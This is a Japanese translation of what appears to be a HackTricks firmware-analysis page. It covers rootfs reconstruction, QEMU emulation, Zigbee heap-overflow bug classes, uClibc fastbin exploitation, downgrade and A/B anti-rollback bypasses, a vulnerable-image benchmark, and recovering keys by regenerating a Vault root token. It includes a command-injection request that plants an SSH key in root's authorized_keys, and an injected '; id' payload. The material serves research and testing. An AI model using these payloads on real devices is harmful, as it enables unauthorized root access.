### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>分割された検証済みルートファイルシステムを再構築してエミュレーションする

SquashFSのスーパーブロックは読み取れるものの、inode、ディレクトリ、フラグメントテーブルのオフセットが不可能な値を示す場合、すぐに`unsquashfs`をパッチしないでください。初期起動バイナリをリバースエンジニアリングし、そこから作成されるブロックデバイスの構成を再現してください。組み込みシステムでは、名目上のルートパーティションが存在していても、別のパーティションから借りたセクターを追加する`dm-linear`マッピングを使って、実際のファイルシステムを構築している場合があります。スーパーブロックだけを確認する検査は成功しても、その後のメタデータブロックがすべてずれていることがあります。<sup>[[11]](#references)</sup>

ファームウェアの算術処理を正確に再現します。特に、長さの単位がバイト、512バイトセクター、4 KiBページのいずれなのかを特定し、シフトと切り捨てを元の順序どおりに再現し、A/Bレイアウトにおけるバンク依存の末尾領域を考慮します。たとえば、`(partition_bytes >> 12) << 3`まず4 KiB境界に切り捨ててから、その結果を512バイトセクター単位で表します。これを`partition_bytes // 512`に置き換えると、追加される領域が数キロバイトずれる可能性があり、その後に続くSquashFSのテーブルがすべて破損しかねません。<sup>[[11]](#references)</sup>

有効な検証手順は次のとおりです。<sup>[[11]](#references)</sup>

1. 検証プログラム/initバイナリから、各`dm-linear`セグメントのソースデバイス、開始セクター、長さを特定します。
2. アラインメントの扱いを変えずに、各領域を連結するかマッピングします。
3. それでも展開に失敗する場合は、予測した境界の周辺の狭い範囲だけを検索し、もっともらしいスーパーブロックだけで判断せず、連続する複数の有効なメタデータ構造が見つかることを必須とします。
4. 再構成したイメージに未変更の`unsquashfs`を実行します。すべてのディレクトリとフラグメントを正常に走査できることは、`unsquashfs -stat`よりも強い証拠です。

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>アナリストが制御するdm-verityの置き換え

アナリストがQEMUカーネル、initramfs、仮想ディスクを制御できる場合、ベンダーの検証用PID 1を小さな静的リンク済みinitに置き換えることで、改変したルートを起動できます。これは**ラボでのブートチェーン置き換え**であり、dm-verity、そのRSA署名、Secure Boot、TPMで封印された鍵を破るものではありません。<sup>[[11]](#references)</sup>

置き換え用initは、元の起動パスの実動作を再現する必要があります。`devtmpfs`をマウントし、`setsid()`を呼び出し、`/dev/console`をファイルディスクリプター0～2に接続し、`/proc`と`/sys`をマウントして、指定されたブロックデバイスを待ちます。編集したルートを読み取り専用でマウントし、古いルートの擬似ファイルシステムを切り離し、新しいマウントを`/`に移動して、`chroot`し、ファームウェア本来の`/sbin/init`を`execve()`で実行します。`MS_MOVE`の**前に** `/dev`、`/proc`、`/sys`を切り離すことで、新しいルートに属するマウントポイントを誤って切り離す事態を避けられます。<sup>[[11]](#references)</sup>

変更可能なデバイス状態は、改変した不変ルートとは分離しておきます。qcow2オーバーレイで元のディスクのLVM状態を保持しつつ、2台目の読み取り専用virtioディスクから編集済みのSquashFSを提供できます。<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>オフラインでのイメージ状態のデバッグ

起動の遅さ、破壊的な起動スクリプト、不安定なコンソールログによって障害の原因が分かりにくい場合は、ゲストの外部で永続状態を調べます。実行中のVMが使用しているオーバーレイは決して接続せず、`qemu-nbd`で公開し、LVMの検出対象を目的のNBDパーティションに限定してから、切断前にボリュームグループを非アクティブ化します。<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

再現性のある障害切り分けには、書き込み可能な安定したボリュームにタイムスタンプ付きのマーカーファイルを書き込み、オフラインで確認します。`/dev/kmsg`、FIFO、一時的なコンソールでは、レート制限やプロセスの早期終了により誤検出が起きることがあります。また、無関係なコードを変更する前に、各層のインターフェースが厳密に一致しているか比較します。`uname -r`と`/lib/modules/`、ディスク上のext4機能とカーネル設定、Mesaの`libGL`の世代とDRIドライバーABI、およびPCI情報から導かれるドライバー名を照合してください。コンポーネントが存在し、`dlopen()`にも成功していても、利用側が異なるABIを想定しているために使えないことがあります。<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>実践的な動的解析

この段階では、実機またはエミュレートされたデバイス環境を解析に使用します。OSとファイルシステムへのシェルアクセスを維持することが不可欠です。エミュレーションではハードウェアとのやり取りを完全に再現できない場合があり、エミュレーションを再起動しなければならないこともあります。解析ではファイルシステムを再確認し、公開されているウェブページやネットワークサービスを悪用し、ブートローダーの脆弱性も調査します。ファームウェアの完全性テストは、バックドアの脆弱性の可能性を特定するうえで重要です。

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>実行時解析の手法

実行時解析では、プロセスやバイナリが動作する環境でそれらとやり取りします。gdb-multiarch、Frida、Ghidraなどのツールを使ってブレークポイントを設定し、ファジングなどの手法で脆弱性を特定します。

完全なデバッガーを使えない組み込みターゲットでは、**静的リンクされた`gdbserver`をデバイスにコピー**し、リモートで接続します。<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zigbee／無線コプロセッサのメッセージマッピング

IoTハブでは、RFスタックが**無線MCU**とLinuxユーザーランドのプロセスに分割されていることがよくあります。次の経路をマッピングすると効果的です。<sup>[[8]](#references)</sup>

1. 無線上の**RFフレーム**
2. 無線MCU上の**コントローラー側パーサー**
3. Linuxに転送される**シリアル／UARTテキストまたはTLVプロトコル**（例：`/dev/tty*`）
4. メインデーモン内の**アプリケーションディスパッチャー**
5. **プロトコル固有のハンドラー／ステートマシン**

このアーキテクチャでは、リバース対象が1つではなく2つになります。コントローラーがバイナリの無線フレームを`Group,Command,arg1,arg2,...`のようなテキストプロトコルに変換する場合は、次の点を特定します。

- **メッセージグループ**とディスパッチテーブル
- どのメッセージが**ネットワーク**から届き、どのメッセージがコントローラー自体から届くのか
- 正確な**メーカー固有の識別フィールド**（例：Zigbeeの`manufacturer_code`およびカスタム`cluster_command`）
- **コミッショニング**、デバイス検出、ファームウェア／モデルのダウンロード段階でのみ呼び出し可能なハンドラー

Zigbeeの場合は、ペアリング通信をキャプチャし、対象デバイスがデフォルトの**リンクキー** `ZigBeeAlliance09`に依存しているか確認します。依存している場合、コミッショニング通信のスニッフィングによって**ネットワークキー**が露出する可能性があります。Zigbee 3.0のインストールコードはこのリスクを低減するため、テスト対象のデバイスで実際に適用されているか確認してください。

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>メーカー固有のプロトコルハンドラーとFSMによって制御される到達可能性

ベンダー固有のZigbee／ZCLコマンドは、標準化されたクラスターよりも有望な標的であることがよくあります。十分に検証されていない**カスタム解析コード**や内部の**FSM**に処理が渡されるためです。<sup>[[8]](#references)</sup>

実践的な手順：

- コマンドディスパッチャーをリバースし、**ベンダー専用ハンドラー**を見つけます。
- **FSMの状態**、**イベント**、**チェック**、**アクション**、**次状態**の各テーブルを特定します。
- 自動的に次の状態へ進む**遷移状態**と、最終的に攻撃者が制御する状態をリセットまたは解放する再試行／エラーブランチを特定します。
- バグのあるハンドラーに常に到達できると決めつけず、デーモンを脆弱な状態にするために必要な正規のプロトコル交換を確認します。

タイミングに敏感なプロトコルでは、Pythonフレームワークからのパケット再生は遅すぎる場合があります。より確実なのは、ベンダー品質のスタックを備えた実機（たとえば**nRF52840**）上で正規のデバイスをエミュレートし、適切な**エンドポイント**、**属性**、およびコミッショニングのタイミングを再現する方法です。

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>組み込みデーモンにおけるフラグメントダウンロードのバグクラス

ファームウェアでは、**フラグメント化されたBlob／モデル／設定のダウンロード**に関するバグクラスが繰り返し見られます。<sup>[[8]](#references)</sup>

1. **最初のフラグメント**（`offset == 0`）で`ctx->total_size`を格納し、`malloc(total_size)`を呼び出して割り当てます。
2. 後続のフラグメントでは、`packet_total_size >= offset + chunk_len`のような、攻撃者が制御する**パケット単位**のフィールドしか検証しません。
3. コピー時に`memcpy(&ctx->buffer[offset], chunk, chunk_len)`を使い、**最初に割り当てたサイズ**との照合を行いません。

これにより、攻撃者は次のパケットを送信できます。

- まず、宣言する合計サイズを**小さく**した有効なフラグメントを送り、小さなヒープ領域を割り当てさせます。
- 次に、**予期されたオフセット**を指定しつつ、より大きな`chunk_len`を持つフラグメントを送ります。
- その結果、最初に割り当てられたバッファをオーバーフローさせながら、その都度行われるチェックを通過する、偽装したパケット単位のサイズを指定できます。

脆弱な経路がコミッショニングロジックの背後にある場合、不正なフラグメントを送信する前に、ターゲットを想定されるモデルダウンロードまたはBlobダウンロード状態へ移行させるため、十分な**デバイスエミュレーション**を組み込む必要があります。

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>プロトコルを利用した`free()`のトリガー

組み込みデーモンでは、ヒープメタデータの悪用を引き起こす最も簡単な方法は、「クリーンアップを待つ」ことではなく、**プロトコル本来のエラー処理を強制する**ことです。<sup>[[8]](#references)</sup>

- 不正な後続フラグメントを送り、FSMを**再試行**状態または**エラー**状態へ移行させます。
- 再試行回数の上限を超えさせ、デーモンに**コンテキストをリセット**させて、破損したバッファを解放させます。
- この予測可能な`free()`を利用して、無関係な理由でプロセスがクラッシュする前に、アロケーター側のプリミティブをトリガーします。

これは特に、組み込みLinuxの**musl／uClibc／dlmalloc系**アロケーターに有効です。チャンクメタデータの破損によって、unlink／unbinロジックを任意書き込みプリミティブに変えられる場合があります。安定した手法は、実際のビンポインターをすぐに上書きしてプロセスをクラッシュさせるのではなく、**サイズフィールド**を破損させて、アロケーターの走査先を**オーバーフローしたバッファ内に配置した偽チャンク**へ誘導することです。

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>バイナリの悪用と概念実証

特定した脆弱性のPoCを開発するには、ターゲットアーキテクチャを深く理解し、低水準言語でプログラミングする必要があります。組み込みシステムではバイナリの実行時保護はまれですが、備わっている場合は、Return Oriented Programming（ROP）のような手法が必要になることがあります。

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>uClibc fastbinの悪用に関するメモ（組み込みLinux）

- **fastbinと統合：** uClibcはglibcと同様のfastbinを使用します。後続の大きなメモリ割り当てによって`__malloc_consolidate()`が呼び出される可能性があるため、偽チャンクは検査を通過しなければなりません（妥当なサイズ、`fd = 0`、周囲のチャンクが「使用中」と認識されること）。<sup>[[6]](#references)</sup>
- **ASLR環境下の非PIEバイナリ:** ASLRが有効でも、メインバイナリが**非PIE**の場合、バイナリ内の`.data/.bss`アドレスは固定されています。有効なヒープチャンクヘッダーに見える領域を狙えば、fastbinの割り当てを**関数ポインタテーブル**に誘導できます。
- **パーサーを停止させるNUL:** JSONの解析時、ペイロード内の`\x00`によって解析を停止させつつ、スタックピボット／ROPチェーン用の攻撃者制御下のバイト列を後ろに残せます。
- **`/proc/self/mem`経由のシェルコード:** `open("/proc/self/mem")`、`lseek()`、`write()`を呼び出すROPチェーンを使うと、既知のメモリマッピングに実行可能なシェルコードを配置し、そこへジャンプできます。

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>ファームウェア解析用に準備されたオペレーティングシステム

[AttifyOS](https://github.com/adi0x90/attifyos)や[EmbedOS](https://github.com/scriptingxss/EmbedOS)などのオペレーティングシステムは、ファームウェアのセキュリティテストに必要なツールを備えた、事前構成済みの環境を提供します。

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>ファームウェア解析用の準備済みOS

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOSは、モノのインターネット（IoT）デバイスのセキュリティ評価や侵入テストを支援することを目的としたディストリビューションです。必要なツールをすべて読み込んだ事前構成済みの環境を提供するため、多くの時間を節約できます。
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): ファームウェアのセキュリティテストツールをあらかじめ搭載した、Ubuntu 18.04ベースの組み込みセキュリティテスト用オペレーティングシステムです。

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>ファームウェアのダウングレード攻撃と安全でない更新メカニズム

ベンダーがファームウェアイメージの暗号署名チェックを実装していても、**バージョンのロールバック（ダウングレード）防止はしばしば省略されています**。ブートローダーまたはリカバリーローダーが、埋め込み公開鍵による署名だけを検証し、書き込むイメージの*バージョン*（または単調増加カウンター）を比較しない場合、攻撃者は有効な署名が付いた**古く、脆弱なファームウェア**を正規の手順でインストールでき、その結果、修正済みの脆弱性を再び持ち込めます。<sup>[[4]](#references)</sup>

典型的な攻撃の流れ:

1. **古い署名付きイメージを入手する**
   * ベンダーの公開ダウンロードポータル、CDN、またはサポートサイトから取得します。
   * 関連するモバイル／デスクトップアプリケーションから抽出します（例: Android APK内の`assets/firmware/`）。
   * VirusTotal、インターネットアーカイブ、フォーラムなどのサードパーティーのリポジトリから取得します。
2. 公開されている更新チャネルを使って、イメージをデバイスに**アップロードするか配信します** :
   * Web UI、モバイルアプリのAPI、USB、TFTP、MQTTなど。
   * 多くの一般消費者向けIoTデバイスは、Base64でエンコードされたファームウェアのデータを受け付け、サーバー側でデコードしてリカバリー／アップグレードを開始する、*認証不要*のHTTP(S)エンドポイントを公開しています。
3. ダウングレード後、新しいリリースで修正された脆弱性（たとえば、後から追加されたコマンドインジェクション対策フィルター）を悪用します。
4. 永続化を確立した後、検出を避けるために最新のイメージへ再度書き込むか、更新を無効にすることもできます。

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>例: ダウングレード後のコマンドインジェクション

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

脆弱な（ダウングレード後の）ファームウェアでは、`md5`パラメーターがサニタイズされずにシェルコマンドへ直接連結されるため、任意のコマンドを注入できます（ここでは、SSH鍵によるrootアクセスを有効化します）。後のファームウェアバージョンでは基本的な文字フィルターが導入されましたが、ダウングレード保護がないため、この修正は意味をなしません。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>モバイルアプリからのファームウェア抽出

多くのベンダーは、Bluetooth/Wi-Fi経由でアプリからデバイスを更新できるよう、完全なファームウェアイメージを付属のモバイルアプリに同梱しています。これらのパッケージは通常、`assets/fw/`や`res/raw/`などのパスにあるAPK/APEX内に暗号化されずに保存されています。`apktool`、`ghidra`、あるいは単純な`unzip`などのツールを使えば、実機に触れることなく署名済みイメージを取り出せます。<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>A/Bスロット設計におけるアップデーター限定のアンチロールバック回避

ベンダーによってはアンチダウングレードの**ラチェット**を実装していますが、*アップデーター*のロジック内に限られます（たとえば、CAN経由のUDSルーチン、リカバリーコマンド、ユーザー空間のOTAエージェントなど）。その後、**ブートローダー**がイメージの署名/CRCだけをチェックし、パーティションテーブルやスロットメタデータを信頼する場合、ロールバック保護を回避できてしまいます。<sup>[[7]](#references)</sup>

典型的な脆弱設計：

- ファームウェアのメタデータには、バージョン記述子と**セキュリティラチェット**／単調増加カウンターの両方が含まれています。
- アップデーターはイメージのラチェット値を永続ストレージに保存された値と比較し、古い署名済みイメージを拒否します。
- ブートローダーはそのラチェットを解析**せず**、選択されたスロットを起動する前にヘッダー、CRC、署名だけを検証します。
- スロットの有効化情報は、パーティションテーブルまたはスロットごとの世代カウンターに別途保存され、検証済みの正確なファームウェアダイジェストに**暗号学的に結び付けられていません**。

これにより、デュアルスロットシステムで**一方のイメージを検証して別のイメージを起動する**操作が可能になります。攻撃者が、現在の署名済みイメージを使ってスロットBを次回の起動先に指定させ、再起動前にスロットBを上書きできる場合、ブートローダーはすでに確定済みのスロットメタデータだけを信頼するため、ダウングレードされたイメージを起動する可能性があります。

よくある悪用パターン：

1. **現行の署名済み**ファームウェアを非アクティブスロットにアップロードし、通常の検証／切り替えルーチンを実行して、そのスロットが次のアクティブスロットになるようレイアウトを設定します。
2. **まだ再起動しないでください**。同じセッション内で、スロット準備／消去ルーチンを再度実行します。
3. 古いブート状態やスロット選択ロジックを悪用し、アップデーターに、直前に有効化した**同じ物理スロット**を消去させます。
4. **古いが署名は有効な**ファームウェアをそのスロットに書き込みます。
5. ラチェットを適用する検証ルーチンを省略し、直接再起動します。
6. ブートローダーは有効化されたスロットを選択し、署名と整合性だけを検証して、古いイメージを起動します。

A/B更新の実装をリバースエンジニアリングする際に確認すべき点：

- 切り替え成功後に更新されない**起動時フラグ**からスロット選択が導出される。
- 古い状態に基づいてスロットを消去する、**現在の確定済みレイアウト**ではなく動作する `prepare_passive_slot()` 風のルーチン。
- **世代カウンター**／アクティブフラグを更新するだけで、検証済みイメージのハッシュを保存しない `part_write_layout()` 風の関数。
- ユーザー空間またはアップデーターのコードに実装されたラチェットチェックで、ROM／ブートローダー／セキュアブートの各段階には**実装されていない**もの。
- スロットの内容を削除して書き換えた後も、スロットを起動可能としてマークしたままにする消去または復旧ルーチン。

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>更新ロジックを評価するためのチェックリスト

* *更新エンドポイント*の転送／認証は適切に保護されていますか（TLS＋認証）？
* デバイスは書き込み前に**バージョン番号**または**単調増加するアンチロールバックカウンター**を比較しますか？
* イメージはセキュアブートチェーン内で検証されますか（例：ROMコードによる署名チェック）？
* ブートローダーは署名／CRCをチェックするだけでなく、アップデーターと**同じラチェットを強制**しますか？
* スロットのアクティブ化メタデータは**検証済みファームウェアのダイジェスト／バージョンに紐付けられて**いますか。それとも昇格後にスロットを変更できますか？
* スロットの切り替えが成功した後、デバイスは強制的に再起動しますか。それとも同じセッション内で後続の更新／消去ルーチンに引き続きアクセスできますか？
* ユーザーランドのコードは追加の健全性チェック（許可されたパーティションマップ、モデル番号など）を実行しますか？
* *部分*更新や*バックアップ*更新のフローでも、同じ検証ロジックを再利用していますか？

> 💡  上記のいずれかが欠けている場合、そのプラットフォームはロールバック攻撃に対して脆弱である可能性が高いです。

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>練習用の脆弱なファームウェア

ファームウェアの脆弱性発見を練習するには、以下の脆弱なファームウェアプロジェクトを出発点として利用してください。

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Damn Vulnerable Router Firmware Project
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Damn Vulnerable ARM Router（DVAR）
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria Labs 仮想マシン 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Damn Vulnerable IoT Device（DVID）
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>脆弱なIoTイメージと修正済みの対照イメージを比較する

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)は、各イメージに1つのデバイスプロファイルと1つの脆弱性を備えた、合成Yocto `qemuarm64`イメージと、比較用の修正済み対照イメージを提供します。<sup>[[16]](#references)</sup>これらはラボ用イメージであり、**ベンダー製ファームウェアではありません**。無線通信に由来するケースの一部では、無線通信をエミュレートする代わりに、MQTTまたはTCP経由でアプリケーションフレームを送信します。<sup>[[17]](#references)</sup>これらは隔離された使い捨て環境でのみ実行し、転送ポートを信頼できないネットワークに公開しないでください。<sup>[[16]](#references)</sup>

エクスプロイトの回帰テストを行うには、イメージとその`-fixed`版をビルドし、**1つずつ**起動して、それぞれに同じ入力を送信します。<sup>[[17]](#references)[[18]](#references)</sup>fixed版ではデバイスとサービスを維持しつつ、対象の脆弱性を取り除きます。<sup>[[18]](#references)</sup>`--only-fixed`は修正済みイメージのみを選択し、`--firmware`はビルド対象を正確なIDに限定します。<sup>[[19]](#references)</sup>Docker ComposeでYoctoイメージをビルドします。ホスト上で起動するにはQEMUと`zstd`が必要です。または、LinuxのDockerホストで`scripts/run-qemu-docker.sh`を使用します。<sup>[[16]](#references)</sup>

たとえば、ベンチマークのリポジトリルートから、スマートプラグのMQTT保守に関する[コマンドインジェクション](../../pentesting-web/command-injection.md)のケースを比較します。<sup>[[17]](#references)</sup>脆弱なイメージを一方のターミナルで起動し、もう一方のターミナルでクライアントを実行します。修正済みイメージを起動する前にQEMUを停止し、同じクライアントリクエストを再実行します。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>クライアントはホストに転送されたMQTTポート`1883`を使用します。脆弱なイメージからの応答には`uid=0(root)`が含まれますが、修正済みイメージでは注入された`id`が実行されないはずです。<sup>[[17]](#references)[[18]](#references)</sup>これは静的な検出結果だけではなく、エクスプロイトの挙動を検証します。

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

その他のイメージIDやプロトコル固有のテストクライアントについては、ベンチマークのデバイスペイロードガイドを参照してください。合成PLCのケースでは、ゲスト側のModbus/TCP`502`をホスト側の`1502`に転送します。基盤となるプロトコルについては、[Modbus](../../network-services-pentesting/pentesting-modbus.md)と[MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md)のページで解説しています。<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>組み込みKMS／Vaultの状態からファームウェア復号鍵を復元する

更新イメージに少量の平文メタデータと大容量の高エントロピーブロブが混在している場合は、何かを総当たりする前にコンテナのトリアージを行います。<sup>[[1]](#references)</sup>

- `hexdump`、`xxd`、`strings -tx`、`base64 -d`、`binwalk -E`を使って、ヘッダー、オフセット、行境界をダンプします。
- `Salted__`は通常、OpenSSLの`enc`形式を示します。次の8バイトがソルトで、残りのバイトが暗号文です。
- Base64フィールドをデコードした結果がちょうど`256`バイトなら、RSA-2048暗号文がランダムなファームウェアパスワード／セッションキーをラップしている可能性が高いことを示す強い手がかりです。
- 同じファイル内にある分離型PGPデータは、多くの場合、真正性のみを保護します。機密性を保つ仕組みだと決めつけないでください。

静的な鍵の探索（`grep`、`strings`、PEM／PGPの検索）で見つからない場合は、秘密鍵だけを探すのではなく、**実際の復号処理経路**をリバースエンジニアリングします。

- アップデーター／管理用バイナリを逆コンパイルし、暗号化されたデータを読み込む箇所、そのデータを復号するヘルパー／API、要求する論理キー名をたどります。
- 抽出したルートファイルシステム内で、KMSの状態（`vault/`、`transit/`、`pkcs11`、`keystore`、`sealed-secrets`）に加え、ユニットファイルや初期化スクリプトを検索します。
- 平文の`vault operator unseal ...`、リカバリーキー、ブートストラップトークン、ローカルKMSの自動アンシールスクリプトは、秘密鍵素材と同等のものとして扱います。

アプライアンスに元のVaultバイナリとストレージバックエンドが含まれている場合、Vault内部を再実装するより、その環境を再現する方が通常は簡単です。

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

複製したKMSのroot権限を得たら：

- 隔離した複製環境内でのみ、Transitキーをエクスポート可能にします：`vault write transit/keys/<name>/config exportable=true`
- ラップ解除キーをエクスポートします：`vault read transit/export/encryption-key/<name>`
- 復元したRSAキーで、KMSが使用したものと完全に一致するパディング／ハッシュの組み合わせを試します。PKCS#1 v1.5による復号や、デフォルトのOAEP復号に失敗しても、キーが間違っている**とは**限りません。Vaultを利用した多くの処理ではSHA-256を使うOAEPが使われますが、一般的なライブラリのデフォルトはSHA-1です。
- ペイロードが`Salted__`で始まる場合は、AES-CBC復号を試す前に、ベンダーのOpenSSL KDF（`EVP_BytesToKey`。レガシーアプライアンスではMD5がよく使われます）を正確に再現します。

これにより、「暗号化されたファームウェア」はより一般的な問題に置き換わります。**アプライアンス側の運用キーを復元し、正確なラップ解除とKDFのパラメーターをオフラインで再現する**ことです。

## <span class="translation-source-anchor" id="training-and-certifications"></span>トレーニングと認定資格

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Claudeを使ったファームウェアのクラッキング：シニアレベルのスキル、ジュニアレベルの自律性](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [ファームウェアセキュリティテストの方法論](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [実践IoTハッキング：IoTを攻撃するための決定版ガイド](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [放置されたハードウェアのゼロデイを悪用する ― Trail of Bitsブログ](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [20ドルのスマートデバイスから、あなたの家へのアクセスを得た方法](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [miが見えたなら、もう乗っ取られている](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Tesla Wall Connectorを充電ポートのコネクターから悪用する - 第2部：ダウングレード防止機能の回避](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [点滅させよう：Philips Hue BridgeのOTA経由での悪用](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [QEMU上のTesla OSをROOT化する パート1：展開](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linuxカーネルドキュメント - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [QEMU上のTesla OSをROOT化する パート2：デバッグと修正](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOSパスワード：脆弱なXOR暗号化によりSPIフラッシュから復元可能（CVE-2026-40639）](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOSパスワード復元ツール](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — ハードウェアハッキングの腕を磨く パート2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Cypherockハードウェアウォレットをハッキングした方法と理由：全貌](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench README](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench ネイティブデバイスのシナリオとペイロード](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench 修正済みツインとファームウェア構築ガイド](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench ビルド選択スクリプト](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [My Arcade Contra Pocket Playerのハッキング - パートII](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
